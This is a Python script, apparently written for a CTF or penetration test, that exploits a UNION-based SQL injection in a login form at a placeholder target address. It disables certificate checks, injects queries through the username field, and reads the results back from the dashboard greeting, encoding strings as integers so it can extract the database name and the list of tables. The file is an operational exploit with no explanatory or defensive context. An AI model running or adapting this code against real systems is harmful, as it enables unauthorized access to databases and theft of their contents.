import urllib.request,urllib.parse,ssl,re,http.cookiejar
U="https://<TARGET_IP>"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def exfil_int(expr):
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx),urllib.request.HTTPCookieProcessor(cj))
    user="' UNION SELECT 1,2,(%s),4,5-- -"%expr
    data=urllib.parse.urlencode({"username":user,"password":"x"}).encode()
    op.open(U+"/login.php",data,timeout=25)
    html=op.open(U+"/dashboard.php",timeout=25).read().decode(errors="replace")
    m=re.search(r"Welcome back,\s*([0-9]+)",html)
    return int(m.group(1)) if m else None
def sstr(expr):
    out=b""; k=0
    while True:
        v=exfil_int("CONV(HEX(CONCAT(0x01,SUBSTRING((%s),%d,7))),16,10)"%(expr,1+7*k))
        if not v: break
        b=v.to_bytes((v.bit_length()+7)//8,"big")
        # strip leading 0x01 marker
        i=b.find(b"\x01"); chunk=b[i+1:] if i>=0 else b
        if not chunk: break
        out+=chunk; k+=1
        if len(chunk)<7: break
    return out.decode(errors="replace")
print("db =",sstr("SELECT database()"))
print("tables =",sstr("SELECT group_concat(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema=database()"))
